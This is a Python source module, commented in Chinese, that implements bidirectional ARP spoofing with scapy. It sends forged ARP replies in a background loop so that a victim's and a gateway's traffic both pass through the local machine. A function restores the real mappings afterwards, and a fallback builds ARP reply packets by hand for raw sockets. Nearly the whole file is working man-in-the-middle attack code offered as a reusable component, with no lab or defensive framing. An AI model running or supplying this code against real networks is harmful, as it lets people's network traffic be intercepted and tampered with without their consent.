"""ARP 双向欺骗模块。

原理：向目标发送伪造的 ARP 应答，声称网关 IP 对应本机 MAC（目标→网关方向），
同时向网关声称目标 IP 对应本机 MAC（网关→目标方向），从而把目标的双向流量
都引到本机。本机需开启 IP 转发，否则目标会断网。

依赖：scapy（pip install scapy）。Linux 下 ARP 应答需要 root 权限。
"""

from __future__ import annotations

import threading
import time
from typing import Optional

from .utils import mac_to_bytes, bytes_to_mac

try:
    from scapy.all import (ARP, Ether, conf, get_if_hwaddr, sendp, srp)
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False

# ARP 协议常量
ARP_OP_REPLY = 2
ETHERTYPE_ARP = 0x0806


class ArpSpoofer:
    """对一组 (target, gateway) 执行双向 ARP 欺骗。"""

    def __init__(self, iface: str, interval: float = 2.0, verbose: bool = False):
        if not HAS_SCAPY:
            raise RuntimeError("需要 scapy: pip install scapy")
        self.iface = iface
        self.interval = interval
        self.verbose = verbose
        self._stop = threading.Event()
        self._threads: list[threading.Thread] = []
        self.local_mac = get_if_hwaddr(iface)

    # ------------------------------------------------------------------
    # 底层
    # ------------------------------------------------------------------
    def _resolve_mac(self, ip: str) -> str:
        """ARP 请求解析目标 MAC。"""
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=3, iface=self.iface, verbose=0,
        )
        if ans:
            return ans[0][1].hwsrc
        return ""

    def _spoof_pair(self, victim_ip: str, spoof_ip: str, victim_mac: str):
        """构造一条 ARP 应答：告诉 victim_ip，spoof_ip 的 MAC 是本机。"""
        pkt = Ether(dst=victim_mac) / ARP(
            op=ARP_OP_REPLY,
            pdst=victim_ip,
            hwdst=victim_mac,
            psrc=spoof_ip,
            hwsrc=self.local_mac,
        )
        sendp(pkt, iface=self.iface, verbose=0)

    def _loop(self, victim_ip: str, gateway_ip: str, victim_mac: str, gateway_mac: str):
        """持续双向欺骗，直到 stop。"""
        while not self._stop.is_set():
            # 目标 → 网关：告诉目标「网关 MAC 是我」
            self._spoof_pair(victim_ip, gateway_ip, victim_mac)
            # 网关 → 目标：告诉网关「目标 MAC 是我」
            if gateway_mac:
                self._spoof_pair(gateway_ip, victim_ip, gateway_mac)
            if self.verbose:
                print(f"[arp] 欺骗 {victim_ip} <-> {gateway_ip}")
            self._stop.wait(self.interval)

    # ------------------------------------------------------------------
    # 公开 API
    # ------------------------------------------------------------------
    def start(self, victim_ip: str, gateway_ip: str,
              victim_mac: Optional[str] = None,
              gateway_mac: Optional[str] = None):
        """启动对单个目标的双向欺骗（后台线程）。"""
        if victim_mac is None:
            victim_mac = self._resolve_mac(victim_ip)
            if not victim_mac:
                raise RuntimeError(f"无法解析目标 MAC: {victim_ip}")
        if gateway_mac is None:
            gateway_mac = self._resolve_mac(gateway_ip)
        t = threading.Thread(
            target=self._loop,
            args=(victim_ip, gateway_ip, victim_mac, gateway_mac),
            daemon=True,
        )
        t.start()
        self._threads.append(t)
        return t

    def restore(self, victim_ip: str, gateway_ip: str,
                victim_mac: str, gateway_mac: str):
        """恢复正常 ARP 映射（把真实 MAC 广播回去）。"""
        # 目标 → 网关 恢复正常
        sendp(
            Ether(dst=victim_mac) / ARP(op=ARP_OP_REPLY, pdst=victim_ip,
                                        hwdst=victim_mac, psrc=gateway_ip,
                                        hwsrc=gateway_mac),
            iface=self.iface, verbose=0,
        )
        # 网关 → 目标 恢复正常
        if gateway_mac:
            sendp(
                Ether(dst=gateway_mac) / ARP(op=ARP_OP_REPLY, pdst=gateway_ip,
                                             hwdst=gateway_mac, psrc=victim_ip,
                                             hwsrc=victim_mac),
                iface=self.iface, verbose=0,
            )
        if self.verbose:
            print(f"[arp] 已恢复 {victim_ip} <-> {gateway_ip} 真实映射")

    def stop(self):
        """停止全部欺骗线程。"""
        self._stop.set()
        for t in self._threads:
            t.join(timeout=2)


# ---------------------------------------------------------------------------
# 纯 Python 实现（无 scapy 时的兜底：手工构造 ARP 报文 + raw socket）
# ---------------------------------------------------------------------------

def build_arp_reply(target_mac: bytes, target_ip: str,
                    spoof_mac: bytes, spoof_ip: str) -> bytes:
    """手工构造一条 ARP 应答（用于 Linux 无 scapy 场景）。"""
    import socket as s

    def ip_to_bytes(ip: str) -> bytes:
        return s.inet_aton(ip)

    # 硬件类型(1=以太网) + 协议类型(0x0800) + 各字段
    htype = struct_pack("!H", 1)
    ptype = struct_pack("!H", 0x0800)
    hlen = bytes([6])
    plen = bytes([4])
    op = struct_pack("!H", ARP_OP_REPLY)
    sha = spoof_mac
    spa = ip_to_bytes(spoof_ip)
    tha = target_mac
    tpa = ip_to_bytes(target_ip)
    return htype + ptype + hlen + plen + op + sha + spa + tha + tpa


def struct_pack(fmt: str, val) -> bytes:
    import struct
    return struct.pack(fmt, val)


__all__ = ["ArpSpoofer", "HAS_SCAPY", "build_arp_reply"]
